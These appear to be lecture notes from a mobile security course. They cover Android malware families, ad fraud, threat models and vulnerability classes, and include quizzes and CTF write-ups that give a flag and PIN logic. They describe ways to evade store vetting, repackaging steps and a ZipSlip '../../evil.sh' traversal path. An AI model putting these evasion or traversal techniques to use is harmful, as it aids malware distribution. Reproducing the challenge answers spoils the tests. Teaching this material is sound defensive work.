- malware may need to use/exploit security vulnerabilities to carry on its malicious actions - discussion on malware will focus on the malicious behavior per se, what's the rationale behind it, various associated techniques

*Why do malwares exist at their core*, wasting time writing malicious software*?*

There are three main thrusts:

- *Just for fun* (as a prank) / bragging rights
- "Hey, now your wallpaper is a pic of Justin Bieber, so funny"
- “I hacked your phone, and I spammed your entire contacts list about it”
- “I don’t like you and I’ll post something stupid on your Facebook”
- *To become rich*
- This is the most common case and is one of the biggest incentives
- Information stealing (and selling)
- Credentials, personal data
- Asking you to pay (ransomware)
- Advertisement
- Bitcoin mining
- Send premium SMS
- *“Targeted” attacks*
- Attacks meant to attack a specific, small set of individuals
- Sometimes a specific person is targeted
- These are the most advanced, sophisticated attacks
- People writing these (or commissioning these) have a lot of money
- Potential targets: political activists, journalists, etc.

*What does malware do and why?* Let’s mention, while thinking about them, several examples on this (quoted every single one of them here just to give you the full perspective of them – not because they are needed):

- Cabir (2004)
- First mobile malware
- It targets Symbian OS
- The payload is a “Caribe” popup message
- Attempts propagation through Bluetooth
- Skull (2004)
- The payload is slightly more annoying
- It corrupts files related to critical functionalities
- SMS / MMS
- web browsing
- camera
- It replaces all icons with skulls
- Plankton (2011)
- Found on the Play Store
- Leak user’s confidential information
- contact list
- bookmark
- browser history
- Monetization strategy
- Confidential information is valuable, especially if it's about thousand-K/millions-M users
- Sell confidential information on the illegal market
- DroidKungFu (2011)
- Found on the Play Store
- Root exploit
- Bot-like capabilities
- Monetization strategy
- Valuable: A botmaster can direct K/M+ bots to do many things
- Examples: distributed denial-of-service attack (DDoS attack), send spam, steal data "on request", device admin and monitoring
- Once again: these "bots" can be sold on the illegal market

There are separate roles involved in the malware actions, which are fulfilled by different people:

- Whoever "writes" the malicious apps ("the developer")
- The actual coder
- Whoever carries on the "infection"
- Who adopts strategies to actual infect users with malware X
- Whoever directs the malware to do XYZ ("the operator")
- Whoever "pulls the trigger"
- Whoever actually decides what the malware should do ("the customer")
- "Bring website xyz.com down"

Moving on with other examples:

- Zitmo (“Zeus In The Mobile”, 2011)
- It is an extension of the notorious Zeus banking Trojan, which primarily targeted personal computers. Zitmo specifically focuses on mobile devices, such as smartphones and tablets.
- This malware is designed to intercept and steal authentication credentials, primarily for online banking services, by injecting malicious code into the communication between the user and the targeted service, avoiding the two-factor authentication - HippoSMS (2011)
- It sends SMS to premium numbers
- Stealthy: all the malware-related SMS are deleted
- Bitcoin Miner (2014)
- Legitimate apps repackaged to mine bitcoins in the background
- These were disassembled to inject malicious code inside devices, given the main app was already written and the mining code is stolen from another app
- Gooligan (2016)
- It stole tokens and authentication credentials, including Google account usernames and passwords. It could also be used to install additional apps from the third-party app store without the user's consent
- Once these credentials were obtained, the malware could fraudulently access Google services, such as Gmail, Google Drive, and Google Photos, among others

Another possible attack vector/category malware is the ransomware, also present in mobile.

- This is a type of malicious software designed to block access to a computer system or files until a sum of money, or ransom, is paid to the attacker
- The victim's data is encrypted, making it inaccessible, and a ransom in money is demanded in exchange for the decryption key or the promise to restore access, putting “pressure” on the user
- Some interesting examples of this kind here

Spyware on mobile devices refers to malicious software designed to *monitor and collect sensitive* *information* from a user's smartphone or tablet *without their knowledge or consent*.

- This often disguises itself as legitimate apps or embeds itself in seemingly harmless applications. Users may unknowingly download and install these apps, giving the spyware access to the device
- Once installed, spyware silently collects several types of data, such as call logs, text messages, GPS location, browsing history, and even keystrokes
- It is designed to remain undetected for as long as possible. It may hide its presence, disguise its activities, or employ other tactics to avoid detection by the user or security software

Examples of these kinds of malwares are:

- FlexiSPY (installable on the target devices), with the following features:
- Call logs/recordings, Facebook/WhatsApp/Skype call logs/recordings
- Email recording, Calendar, Location tracking, SIM changed notification
- Keylogger, Application Screenshot
- Remote photo acquisition
- Some features require root: they help
- "Installation Service"
- Quite expensive:
- Premium: \$99 / 3 month
- Extreme: \$199 / 3 months
- Android RCS
- Sophisticated malware used for "targeted attacks"
- State-sponsored attacks, Advanced Persistent Threat (APT)
- Developed by HackingTeam
- Italian security company, selling their products to (shady?) governments
- Irony points: they got hacked, all private emails/info on WikiLeaks
- Lengthy list of SMS-controllable “features”
- Leak the victim’s private conversations, GPS location, and device tracking information, capture screenshots, collect information about online accounts, and capture real-time voice calls

Let’s discuss now advertisement malware & frauds. There are several money-related malware and frauds related to these and an overall complex ecosystem to analyze, given malware authors can abuse the system in multiple ways. The following is an example of an ad ecosystem:

![Image on page 97, not described yet](images/72e456c4f7ca.webp)

Ad fraud and malware can occur through fake clicks, impersonation, and malicious ads. Malicious actors use tricks like cloaking and SDK spoofing. Prevention includes fraud detection, security measures, and user education—stick to official app stores, keep devices updated, and be cautious with ads and links.

There are many ad frameworks (e.g., Google's Admob, InMobi, Flurry, LeadBolt, AirPush, etc.). They differ from many aspects:

- money they pay to the app developer
- the cost for the advertiser
- how aggressively the ad is delivered (which technique?)
- the level of "retargeting" they can offer

Some have *very* shady/annoying practices; they may employ intrusive ad formats, excessive frequency, or misleading content, leading to a negative user experience. Practices like auto-redirects, deceptive ads, or excessive data collection can be considered shady or annoying.

Let’s then discuss the adware, which are aggressive advertisement techniques:

- notifications (sticky), shortcuts, overlays, in-app & abstract banners
- ads that pop out "out of nowhere" so you don't know which app is responsible for which ad - ads in the "lock screen" view

This is not technically a fraud, but it's annoying for the user:

- but he is more likely to click on an ad → more money
- if he is too annoyed & he finds the culprit app → uninstall

An example of this are *annoyware*, software that continuously shows reminders or pop-up windows to remind users to perform a particular action, such as registering or buying software. They often employ the usage of the fake “X” buttons, scaring the non-expert user with safety related ads.

Here we explain how an ad click fraud happens:

- An app embeds ads, and it simulates user's clicks
- App and ad views live in the same sandbox
- To the ad network, it seems that the user clicked on ads!
- App developer gets money
- The ad framework/the publisher gets money as well
- Net result
- The advertiser/brand gets scammed
- The advertiser loses trust in the publisher
- It's in the publisher's best interest to show they detect/combat frauds

Automated traffic detection is a process used by online platforms, such as advertising networks or websites, to identify and distinguish between legitimate user interactions and those generated by automated bots. The goal is to ensure that the traffic and user engagements are authentic:

- Automatic clicks are/were easy to detect
- Quite simple interactions, "easy" to distinguish user vs. bot
- Bots are now simulating real user's behavior
- They can simulate users filling forms and watching videos
- Recent massive ad fraud: link
- Millions of users "infected" and "tracked"
- "By copying actual user behavior in the apps, the fraudsters were able to generate fake traffic that bypassed major fraud detection systems.

Click farms refer to operations where large groups of low-paid workers, often located in various parts of the world, are employed to engage in activities such as clicking on online ads, liking social media posts, or performing other actions that contribute to artificial engagement metrics.

- Unlike automated bots, click farms utilize actual humans to interact with digital content - "Large groups of low-paid workers whose job is to click on ads"
- We are talking about "actual humans"
- Interesting example for you to see here

Hiding ads in mobile apps involves deceptive practices where the app utilizes multiple ad frameworks, and some of the ads are intentionally concealed from the user. The aim is to make both the publisher (app developer) and the advertiser believe that the ads have been displayed to the user when, in reality, they are hidden from view.

- Ad stacking involves placing multiple ads on top of each other within the app's layout. Only the topmost ad is visible to the user, while the others remain hidden beneath it.
- Pixel stuffing is a technique where ads are sized to fit within tiny, often 1x1 pixel views. The ad is so small that it becomes practically invisible to the user.

Installation referral stealers refer to deceptive practices where an app or a company artificially boosts its installation numbers by stealing or manipulating the credit for installations that should be attributed to other sources.

- In a major scandal reported by BuzzFeed, Cheetah Mobile, a Chinese company, faced accusations of a multi-million-dollar scam involving installation referral stealers. The controversy revolved around eight apps with a staggering total of more than 2 billion downloads. Updates here.

This procedure basically allows for listening to the latest apps installed and trying to emulate the action user did to trigger the app installation.

- App developers pay 50 cents → \$3 to partners that help drive new installations - Mechanism based on "Installation referrals"
- A just-installed app can "look back" and check "which device / app / ad framework" should be thanked for the installation

The fraud happens via *click flooding* and *click injection*. Consider this process on the mentioned Cheetah Mobile apps:

- The Cheetah apps listen for when a user downloads a new app
- As soon as a new download is detected, the Cheetah app sends off clicks to ensure it gets "the last click"
- It wins the bounty (even though it had nothing to do with the app being downloaded) - This is true even in cases when no ad was served, and they played no role in the installation

It starts the just-installed app without the user’s knowledge:

- This helps increasing the odds that it will receive credit for the app install, as the bounty is only paid when a user opens a new app
- "They passed the attribution through many ad networks to hide the fact that so many attribution wins are coming from these apps"

A particular example is the "Kika keyboard" app:

- It tracked keywords typed by users when they were searching for apps
- It generated a series of clicks in an attempt to claim the bounty of potential future installations

Ad targeting is a core feature of many ad frameworks, enabling advertisers to customize and optimize the delivery of ads to specific groups of users. The process involves building a profile for each user based on their behavior, preferences, and other relevant data, customizing the user profile.

- Ad targeting: "the ability of tailoring which ads are shown to which user"
- Ad framework builds a "profile" of each user
- Profile ⇔ "User X likes Nesquik"
- This is one of the key feature of Facebook
- They know everything about you from your "likes", "pages you visit", "websites you visit"
- Also some user searches inside search engines like Google: gather as much data as possible and selling it to partners.
- From Android O, "ANDROID\_ID" is unique per device / per signing key

Cross-device tracking (XDT) is a technology and practice used in the digital advertising and analytics space to monitor and link a user's activities across multiple devices. The primary goal is to create a cohesive and unified user profile spanning various devices:

- Users browse the web via their laptop and via their mobile devices
- "Chrome on laptop" profile is not linked with "Android device" profile
- This can allows an attacker to attempt to "link" users behind many devices

XDT enables ad re-targeting:

- User is in front of her television, and an ad about Nesquik is shown
- The user's mobile device "detects" that Nesquik ad was just shown
- Ad framework within mobile app pops out with a Nesquik-related ad

How can it be done? An example might be Google, which can track you across devices because most users are "logged in" in all of them (for example, users are logged in their Chrome browser on their laptop and on their Android devices, thus establishing a link between them).

![Image on page 100, not described yet](images/8bd02f76a982.webp)

Another more advanced technique currently in research and also can be read here and use case here is Ultrasound-based

Cross-Device Tracking, which allows to track users across multiple devices (smartphones, PCs, televisions).

The idea is simple: the microphone on your mobile device is used to "pick up" ultrasound-based "beacons" emitted by other devices around you (television, laptop, etc.).

*How does malware get on your phone?*

There are multiple security mechanisms to bypass:

- Google Play Store’s vetting (selection) process
- Each app needs to be manually installed
- Why would a user install these malicious apps?
- Many security mechanisms on Android
- Permission system: the user is asked for everything

We will analyze each one, starting from Google's Vetting Process:

- Google scans each APK submitted to the Play Store
- The app needs to pass security checks
- Only after the app has passed all the checks, it is accepted to the store and users can start downloading it

In this vetting process, several security checks are employed:

- Static program analysis
- It consists in trying to understand what the app is doing without running it
- It looks for common "malicious" patterns
- Dynamic program analysis
- Same goal, but it actually runs the app (about 5 minutes) and logs what it does
- They run the apps within emulators (this is my understanding)
- Analysis on metadata of the app / app developer

There are many bypasses on this however:

- Bypassing static analysis
- Code obfuscation
- Dynamic code loading (now "against the policy", but can be undetected) - Bypassing dynamic analysis
- Emulators can be detected → malicious functionality is not executed
- Intentionally delayed functionality
- Check for user's presence
- Note: Google can only control the Play Store
- Google can't "prevent" malware to be published on 3rd-party stores

Once Google's vetting process is bypassed, how to convince the user to install a specific app? There are several strategies are involved:

- Social Engineering (a very complete – book – interesting read on this alone here)
- Somehow convince the user that the app he is looking for is exactly yours
- Possible techniques
- Upload similar-looking apps on the store and hope the user is tricked
- Malicious ads point the user to the wrong app
- Offer the "free" version of an otherwise "paid" app
- Offer "extra features" with respect to the "basic" version of the app
- This happens with every single famous Android app, so you will see some fake names or guides on apps which are just fake – just explore the Play Store and you will easily see - Repackaging
- This is very trivial from the technical standpoint
- download app A
- unpack it
- add "feature XYZ"
- repack it
- upload it with slightly different name (or somewhere else)
- There are some use cases on this
- Paid app is repackaged / re-uploaded as "free" but with
- Advertisement → the 'malware' author gets ads money
- Tracking functionality to steal user's data
- Actual malicious functionality
- Repackaged free apps are advertised with extra features
- These extra features may not even exist
- Benign-becomes-malicious aka "turning bad"
- App that is initially benign suddenly becomes malicious
- All users will be infected at the next update (which happen automatically)
- How can this happen?
- "Legal" change of ownership
- The app is sold to a new "developer", who abuses the popularity of the app to start with an already big user base
- The developer gets hacked
- An entire software editor gets hacked

An example on this is *XcodeGhost*, which was a significant malware incident that affected iOS app developers and users.

- It was compromised version of Apple's Xcode, the integrated development environment (IDE) used for iOS app development, published on Chinese Market
- The compromised Xcode, named XcodeGhost, included a malicious code that allowed it to inject unauthorized components into apps being developed.
- Many apps were modified with malware as a result, having over 4000 "benign" apps infected (including WeChat)
- Malicious behavior included
- stealing user device information
- read/write clipboard
- hijack opening URLs

Even if the attacker can install an app, there are many security checks / mechanisms in place. This is when "security vulnerabilities" kick in:

- malware can bypass permission checks, mount privilege escalation attack, attack other user's apps, get code execution on your phone by just being on the same Wi-Fi

#### 12.1 QUESTIONNAIRE 7 – LECTURE 8

1) Which one is the least likely motivation for developing a malware?

a. Financial gain b. Causing chaos, damaging devices, or disrupting the normal functioning of systems c. Espionage

2) Which of the following malware types is least likely to exploit SMS premium services for unauthorized charges or subscriptions in Android?

a. Spyware b. Keyloggers c. Adware

The second one it’s the least related in this specific question.

3) Which of the following actions is least associated with mobile ransomware?

a. Encrypting files and demanding a ransom for decryption. b. Displaying intrusive advertisements on the device. c. Locking the device and demanding a ransom for unlocking.

4) Which of the following activities is least associated with spyware on mobile devices?

a. Gathering sensitive information such as login credentials and personal data. b. Monitoring and recording user's keystrokes and online activities. c. Displaying intrusive advertisements on the device.

5) Who DOES NOT gain money in an advertisement framework used in a mobile context?

a. The advertisement framework developer b. The user c. The mobile app developer

6) Which of the following is NOT a characteristic of adware?

a. It can slow down your mobile device b. It is a type of virus c. It displays unwanted advertisements

Adware is not a virus (which propagates between devices), but a malware.

7) Which of the following is a way to prevent cross-device tracking on mobile devices?

a. Disable ad tracking in your mobile device's settings b. All of the above c. Use a VPN or Tor

8) Which one is NOT a feasible way for an attacker to install a malware on the victim device?

a. Social engineering b. Repackaging attack c. Triggering the automatic installation of the malware

9) Which of the following statements least accurately describes an Android repackaging attack?

a. An Android repackaging attack disguises malicious code within a legitimate app to deceive users and bypass security measures b. An Android repackaging attack involves modifying a legitimate app's package name and signing it with a different digital certificate c. An Android repackaging attack is a technique used to intercept and modify network traffic between an Android device and external servers

#### 12.2 CHALLENGE 10 – GOINGNATIVE

For this challenge was given no description/text inside the usual Google Form, so nothing to report here. We’re only given the .apk file, for us ready to inspect.

Solution

Let’s start from the usual:

```
jadx -d out goingnative.apk
From the path “out/sources/com/mobiotsec/goingnative/MainActivity.java”, there
```

are some interesting things to notice:

- there is a native function checkFlag
- there is a library which is being loaded, which is “goingnative”
- the function splitFlag, which checks if the flag in the format FLAG{XXXXXXXXX} and if it is 15-character long

The function splitFlag uses code from the dynamic library and we can use some tool like Ghidra/IDA (here, the first one will be used) to analyze the library. This can be found in the resources folder, precisely

```
inside “out/resources/lib/x_86_64/libgoingnative.so”.
```

In the list of functions, we can notice

```
“Java_com_mobiotsec_goingnative_MainActivity_checkFlag” function, which contains a
```

validation over the flag being input, giving “Correct flag” or “Invalid flag” as output. There is a loop evaluation going on to check if the input

The key part is found inside the validate\_input function, specifically in the check for three parts of the string: “status”, “1234” and “quo”. This undergoes the observation of the *strtok* function, which puts a delimiter between all chars. We still don’t know what such delimiter can be; one chance can be putting the underscore which is the usual delimiter as char or either trying the app itself executing via the

```
MainActivity.
Inputting it, this confirms the flag is: FLAG{status_1234_quo}
```

#### 12.3 CHALLENGE 11 – GOINGSERIOUSNATIVE

For this challenge was given no description/text inside the usual Google Form, so nothing to report here. Inside the form we notice there is a PIN input to give. We’re only given the .apk file, for us ready to inspect. Solution

Let’s start from the usual:

```
jadx -d out goingseriousnative.apk
```

From the path

```
“out/sources/com/mobiotsec/goingseriousnative/MainActivity.java” there are
```

some interesting things to notice:

- there is a native function checkFlag
- there is a library which is being loaded, which is “goingseriousnative”
- the other parts of the code simply set a text being changed, before, currently and after, the on click we get a string which gets set in the main widget. The value of the flaf is in clear, but as said, a PIN is required and so we will delve into further analysis.

We can see the binary gets loaded and we will look into

```
“out/resources/lib/x_86_64/libgoingseriousnative.so” with a tool like Ghidra.
```

In the list of functions, we can notice

```
“Java_com_mobiotsec_goingnative_MainActivity_checkFlag” function, which uses two
```

parts; *preprocessing* checking inputs and *validation*.

The Checkflag itself does nothing, instead the *preprocessing* is much more interesting. We can see there’s a loop here, using a delimiter with the strtok function. This time IDA tells us more things; we can see there is an input going on, using the sscanf function with the %d frmat, which convert an input string called *s* into the decimal format. Before the strtok function, there is the increment of a counter (ecx value, so var\_44) and the result of such elaboration inside the var\_20 register.

We can also see an instruction which applies a shift over the current counter value, multiplying it by 4 given it is an integer. The result of such computation is hence saved into an array of integers, given a correct validation or -1.

The validate function gets called in the middle of preprocessing and actually takes back the computation from such function; we can see there is a compare between 5 and the actual value; it then jumps towards where the validate will receive the array of integers as argument and applies the delimiter character with the string. The Rbp+var\_14 is the loop counter, while the Rbp+var\_10 is the array of integers which is received from *rdi* register as parameter.

The compare actually checks if the strings is made by 5 tokens; if decompiled in Ghidra, we see the loop iterates 5 times, one for each digit. There is also the compare with the value 64h (100 in decimal representation). The jge assembly instruction makes us understand there is a compare between that value and the sum of such, which creates a 5-digit PIN which sum should be greater than *100*. If it less than that value, it returns (Ghidra shows this).

### 13 THREAT MODELS AND VULNERABILITIES (LECTURE 9)

We explored what *an attacker would like to do*, giving a *list of possible malicious* behaviors assuming an attacker has arbitrary code execution and arbitrary privileges. Here, we will explore the "*how*" an attacker can do what he wants and how he can bypass security protections and security vulnerabilities.

A security vulnerability (aka “security bugs”) is defined as a weakness that allows an attacker to perform actions that:

- were *not meant to be possible*
- have some *negative security repercussions*

Some vulnerabilities are much more important than others, given:

- they are all different
- they have each a unique way on how to *classify* them and *determine their severity*

A threat model outlines what it is assumed an attacker *can* do and *cannot* do.

- *Weaker* requirements are implicitly *included*
- E.g., app installed as root
- *Stronger* requirements are implicitly *excluded*
- E.g., app cannot run in trusted environment

Keeping the threat model in mind is of critical importance when discussing *attacks* and *defense* systems:

- Attack X is possible under threat model T
- Without knowing T, all attacks could be trivial / impossible
- Defense system Y is effective under threat model T
- Without knowing T, all defense systems could be safe / vulnerable

Let’s assume the following *threat modelling for attacks*:

- "I can write arbitrary files assuming I have code execution as third-party app"
- "I can write arbitrary files assuming I have root access"

Rule of thumb to judge usefulness of a "new" attack:

- If assuming threat model T, you knew how to achieve goal G already (without using the added info), this is not interesting

There are exceptions: if the new attack shows a completely new technique, then it could still be interesting (in cybersec, everything is interesting in terms of experience).

Consider now the *threat modelling for defense systems*:

- App sandbox is useless when attacker is root
- A defense system may not be able to protect from all attackers, but if it *protects from* *"frequent" threat models*, then it's useful nonetheless
- If defense *doesn't restrict anything* an attacker could do without it and in any scenario, then it’s considered *useless*
- This is not always true however: consider *defense in depth*
- holistic protection – approach using multiple layers of security employing different defense mechanisms according to the attack

There are many possible threat models, some are useful. Let’s list some common threat models:

- Malicious app on victim's device with
- arbitrary permissions
- permission X and Y
- zero permission
- *Type of permission* X (e.g., "normal" vs. "dangerous") is particularly important for risk assessment
- How easy is it for an attacker to get permission X?
- Requirement for user's "permission acceptance" makes everything more complicated

From the attacker point of view, consider the scenario where he:

- Knows victim's *phone number*
- Can lure the victim to *visit an arbitrary URL*
- Is on the *same "network"* of the victim
- Can run code as a *privileged user* (root, system)
- Can run code in the *kernel*
- Can run code in a *Trusted App* (TEE userspace)
- Trusted Execution Environment (TEE) helps code and data loaded to be confidential and intact – included inside Linux kernel
- Can run code as within the *TEE OS*
- Has *physical access* to the device

We can discuss *three classes* of common threat models (reference here):

- Remote attacker
- Does not interact with victim, but just uses remote resources
- E.g., email/malicious webpages/SMS/network protocols/Internet
- Proximal attacker
- Attacker closer (from a physical point of view) to the victim
- E.g., SMS/NFC/Wi-Fi/Bluetooth/hardware-based attacks
- Local attacker
- Attacker can have physical access to the device itself/can install malicious apps
- E.g. Misconfigured permissions/Weak authentication mechanisms

The threat model determines the attack surface, which is the sum of the different points (the "attack vectors" – entry points) where an unauthorized user (the "attacker") can try to enter data to or extract data from an environment.

There is usually a gap between "threat model" and "what the attacker wants to do"

![Image on page 107, not described yet](images/2a8ca1867fab.webp)

Let’s give a *vulnerability characterization* according to their high-level type – aka “what kind of bugs”:

- EOP: Elevation of Privilege
- A security issue where an attacker gains higher-level access or permissions
- E.g., a regular user which somehow obtains administrator-level access, it's an elevation of privilege vulnerability (like using user trusted code and gaining higher privileges)
- RCE: Remote Code Execution
- An attacker can execute code on a target system remotely
- If an application or system is susceptible to remote code execution, an attacker could potentially take control of the entire system
- ID: Information Disclosure
- This involves the unintentional exposure of sensitive information
- It could include anything from login credentials to personal data. It's a risk when unauthorized parties can access information they shouldn't have
- DOS: Denial-of-Service
- It aims to disrupt the normal functioning of a system, network, or service, making it temporarily or indefinitely unavailable (source unavailable)
- This can be achieved by overwhelming the target with a flood of traffic or exploiting vulnerabilities to exhaust resources; physically, it can also mean bricking

Vulns are more/less important depending on *which device hardware/software component is affected* (for example, considering where the bug appears) – we are understanding the “where” of the bug. Here you can see a number of relevant process types, better understanding the “where” (reference here):

- *Constrained* process
- process *more limited* than a normal application
- *Unprivileged* process
- *third-party* app
- *Privileged* process
- *Trusted Computing Base* (TCB) – have a read at this to get a good grasp out of this
- kernel, has capability to load scripts into a kernel component, baseband
- kernel-equivalent user services (init*,* ueventd*,* vold)
- *Bootloader*
- *Trusted Execution Environment* (TEE) – for Android see here
- secure area of a main processor
- helps code and data loaded inside it to be protected as confidential and integral
- in case of Android, it’s based on Trusty API and is virtualized by ARM TrustZone

There are still two aspects of the where:

- In *which* component is the bug?
- Is this component privileged?
- In *which* part of such component is the bug?
- Input processing?
- Can the attacker reach it?
- If yes: great
- If no: no matter what the bug is, it may be useless

The combination of the "type" of bug and "where" it is (i.e., which component is affected) determines its severity and relevance. The question to answer is: how "easy" is it to "exploit" and how much "powerful"?

Exploitation is the process of "taking advantage" (i.e., "exploiting") a vulnerability so that an attacker can perform unintended actions.

- Specific vulns may be exploited only by specific attackers
- *Threat model* analysis tells us "*which types of attackers* can exploit which vulns".

The severity of a vulnerability is calculated as follows: Severity= ease of exploitation ∗damage - *Ease of exploitation* refers to how straightforward it is for an attacker to leverage a vulnerability and successfully compromise a system or network

- Factors such as the simplicity of the attack, availability of tools or exploits, level of skill required are considered
- *Damage* of a vuln also depends on the type of victim, looking at the effects on the system itself

To determine their importance, Google assigns a “*severity” score* to each bug according to a scale measured as “Low”, “Moderate”, “High” and “Critical”. Specifically:

- The score is assigned depending on the combination of
- *type of bug* / what the attacker can achieve
- which *component* is affected
- under which *condition* it can be exploited
- The score determines *how Google prioritizes its fix* and deployment of the patch - There are many different possibilities
- Conceptually, a severity can be assigned to each combination of the relevant aspect
- Full list of Android severities shown here
- More generic alternative (but of dubious utility)
- CCVS: Common Vulnerability Scoring System (wiki)
- Numeric score from 0 to 10
- Several metrics are combined via a numeric expression
- Access vector, attack complexity, authentication, impact vs. CIA triad, etc.

Attackers can take different bugs and "chain" them (called in jargon, *vulnerability chaining*); consider:

- Chainspotting: Building Exploit Chains with Logic Bugs (wrong on slides the link, right one here)
- Chain of 11 bugs across 6 unique applications
- Net effect: remote attacker can install + run arbitrary APK

Discussing the *vulnerability tracking* there are thousands of bugs are discovered every year.

- Important to track them + convenient way to address them
- To *reference* specific vulns when discussing about their details
- To *describe* which vulns are fixed in a security update of an affected component
- To *distinguish* between similar (but different) vulns affecting the same component

A common tracking is the *Common Vulnerabilities and Exposures (CVE) system*, reference for known security vulns.

- They are in the CVE−\< year\> −\< id\> format
- Example: CVE-2015-3864
- The CVE is assigned during the vuln disclosure / fixing process
- Several databases that systematize available information over the different CVEs (e.g. here) - Several other info you can find on the Android monthly security bulletins here
- They gather info like CVE, type, component affected, severity (and its rationale), relevant threat models, attack vectors

#### 13.1 QUESTIONNAIRE 8 – LECTURE 9

1) Which of the following actions is an attacker not able to perform when gaining root access on a device, thus introducing a novel attack if managing to complete it?

a. Install and run a malicious app b. Modify system files and configurations c. Perform a software update for increased security

2) Specify which of the following attack scenarios is less common:

a. NFC Hacking b. Phishing Attacks c. Malicious App Downloads

3) Assuming the attacker can lure the victim to visit an arbitrary URL, which attack would not be able to complete?

a. Remote Device Takeover b. Drive-By Downloads c. Phishing Attack

4) If an attacker successfully runs code in the kernel of a mobile device, which attacks cannot he complete?

a. Rootkit Installation b. Privilege Escalation c. Complete Remote Control

5) Which of the following statements accurately describes the process of exploitation in cybersecurity?

a. Exploitation is the process of "taking advantage" of a vulnerability so that an attacker can perform unintended actions. b. Exploitation is the process of enhancing system performance and efficiency. c. Exploitation is the process of identifying and patching vulnerabilities in software.

6) When assessing the severity and relevance of a bug, what factors play a crucial role in determining its impact?

a. The combination of the "type" of bug and "where" it is (i.e., which component is affected). b. The programming language used to develop the software. c. The target victim device.

7) Among the following ones, select which is NOT an EOP attack (where EOP = Escalation Of Privilege, I write it for you to remember) a. Remote attacker ⇒ local attacker b. Attacker with code execution with app's sandbox ⇒ write files in its private directory c. Attacker with code execution with app's sandbox ⇒ system user/root

8) What does the term "attack surface" refer to in the context of cybersecurity?

a. The sum of the different points (the "attack vectors") where an unauthorized user (the "attacker") can try to enter data to or extract data from an environment. b. The level of encryption used to protect sensitive data. c. The total number of physical servers in an organization's data center.

### 14 CLASSES OF VULNERABILITIES (LECTURE 10)

There are many classes of vulnerabilities and here we discuss the ones related to mobile devices. The list is not exhaustive, and we will discuss them by attack surface.

The attack surface *enumeration* is from high-level to low-level:

- the user
- apps (third-party apps and system apps)
- system components / operating system
- hardware (RAM)

Starting from *attacking the user*:

- the main attack vector here is social engineering
- this regards trying to steal some information or encouraging the victim install a malicious application, promising a reward and so forth
- another example is the phishing attack, relying on the user feelings to get access to sensitive data
- there can be even a physical attack, e.g. accessing into a building and steal users data

When *attacking apps*, many things can go wrong in many different ways. There are two main aspects:

- What
- Attacker may *abuse sensitive resource/permission* the app has access to
- Attacker may *leak sensitive information* the victim app has access to
- How
- How can an attacker interact with a target app?
- *Entry point enumeration*
- Identifying possible ways to attack systems/networks/organizations

Several scenarios which can lead to attacks:

- App connects to network backend
- If network is in clear text and not encrypted, everything can be modified in realtime (man-in-the-middle between the app and the server)
- Dynamic code loading
- Execution of malicious code at runtime exploiting the app itself
- Cryptographic vulnerabilities
- These come with the cryptographic APIs that come from the Android framework or some not well-designed APIs
- If the application relies on a weak API, cryptography can be broken

There is the so-called Confused Deputy Problem, which is a security issue where an entity that doesn't have permission to perform an action can coerce a more-privileged entity to perform the action.

- Consider app A

![Image on page 112, not described yet](images/5008d3556ae6.webp)

- it has access to sensitive information
- it contains functionality using sensitive permissions
- The problem arises when app A doesn't properly protect such sensitive aspects from other apps
- Figure here shows application B relying on vulnerabilities of A

Let’s consider other subset of attacks:

- Component Hijacking (CH), which aims at gaining unauthorized access to protected resources of an app through its exported components
- Permission/Capability Leak, which occurs when a vulnerable application performs a privileged action on behalf of a malicious application without permission
- One example is the Permission/Capability Leak in Android, where app B can "use" permission X via app A – this is an instance of Confused Deputy Problem
- This can lead to security problems, such as app B invoking app A's code protected by a permission directly from A's exported components without the user's UI operation - Content Leaks and Pollution, which refers to the disclosure of private in-app data and the manipulation of security-sensitive in-app settings or configurations, respectively
- This can occur when content providers, which act as wrappers around databases, allow excessive access to external apps, for example with:
- Content leaks can result in the exposure/disclosure of various types of private data, such as SMS messages and contacts
- Content pollution can lead to unauthorized changes to in-app settings/configurations
- Overpermissioning, which occurs when an application requests or receives more permissions than it needs to properly function, representing an unnecessary risk
- This can lead to the potential abuse of permissions, especially if the app is affected by the confused deputy problem, where the excessive permission could be exploited - Zip Path Traversal, also known as *ZipSlip*, is a vulnerability related to the handling of compressed archives, such as .zip files (would have never guessed by the name, am I right?)
- Many libraries/frameworks are affected by a "unsafe unzip path traversal" problem.
- A zip file can contain a relative ../../evil.sh file path
- When unzipped, it can overwrite files in different directories
- File write to code execution via cached DEX overwrite

More in detail over this one:

- It involves a directory traversal attack through a specially crafted zip file that contains "../" in its file paths, allowing an attacker to extract the contents to an arbitrary directory - The underlying reason for this vulnerability is that the default library from the java.util.zip package doesn't check the names of the archive entries for directory traversal characters
- Special care must be taken when concatenating the name extracted from the archive with the targeted directory path
- Some concrete examples here and here

An example or remote code execution on Samsung Keyboard:

![Image on page 114, not described yet](images/85179192ac9e.webp)

![Image on page 114, not described yet](images/8b01e31cdaa7.webp)

Apps can have native code components, written in C/C++.

- As we all know, C/C++ can be vulnerable to a number of memory corruption vulnerabilities
- E.g. buffer overflows, dangling pointers, use after free, type confusion, etc.
- The attacker can “reach” these components and there’s the need to avoid those
- To mitigate these, developers should follow best practices such as bounds checking, proper memory management, and input validation

For any given API X, it's likely there is a way to misuse it. We now analyze the *attack surface on system* *components/operating system*.

- Bugs can affect the Android framework / OS itself and there are many: tens of vulns every month.
- They can affect different components
- Framework, media framework, system, kernel components, Qualcomm components

One possible attack is the Unsafe Self-Update:

- this allows a malicious app to strategically declare a set of new system and signature permissions that may not exist on the older Android version, but are granted automatically once the system is updated, leading to privilege escalation attacks through OS updating - this stems from vulnerabilities present inside *Android PMS* (*Package Management System*) called *Pileup flaws* (reference here)

When attacking the system, vulns in some components usually lead to higher severity. Consider for example the Media framework:

- The framework processes, among many things, images
- Bugs are often in media parsing
- Media parsing is often "triggerable" remotely
- MMS, email, visiting a website
- The mere fact that these code components can be reachable by a remote attacker is already enough to make these bugs more dangerous

We can discuss also about the Stagefright bug, a set of several critical vulnerabilities in Android's media processing library, affecting millions of Android devices.

- These vulnerabilities in media parsing could be exploited to achieve remote code execution by sending a specially crafted MMS message, downloading a video file, or opening a page embedded with multimedia content
- It was considered the biggest security vulnerability in Android at that time, prompting Google to create monthly security bulletins to address such issues

We can see an example here:

![Image on page 115, not described yet](images/3326903df33c.webp)

![Image on page 115, not described yet](images/49d598077005.webp)

Baseband vulnerabilities refer to memory corruption issues that can be exploited when a phone connects to a malicious base station, leading to remote code execution in the baseband processor.

- An attacker can trigger these vulnerabilities, even a proximal one, and may allow the attacker to compromise the device without user interaction
